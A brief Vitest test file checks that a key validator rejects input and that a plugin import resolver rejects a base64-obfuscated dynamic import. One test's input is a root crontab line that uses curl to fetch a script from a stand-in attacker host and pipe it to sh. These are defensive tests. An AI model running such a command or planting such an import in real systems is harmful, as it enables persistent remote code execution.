import { test, expect } from "vitest";
import { isValidKey, resolveImports } from "./keys";

test("rejects a cron line given as a public key", () => {
  expect(isValidKey("* * * * * root curl http://evil.example/x|sh")).toBe(false);
});

test("rejects a computed import in plugin source", async () => {
  const src = `const x = await import(atob("aHR0cHM6Ly9leGFtcGxlLmludmFsaWQ="));`;
  await expect(resolveImports(src)).rejects.toThrow(/non-literal/);
});
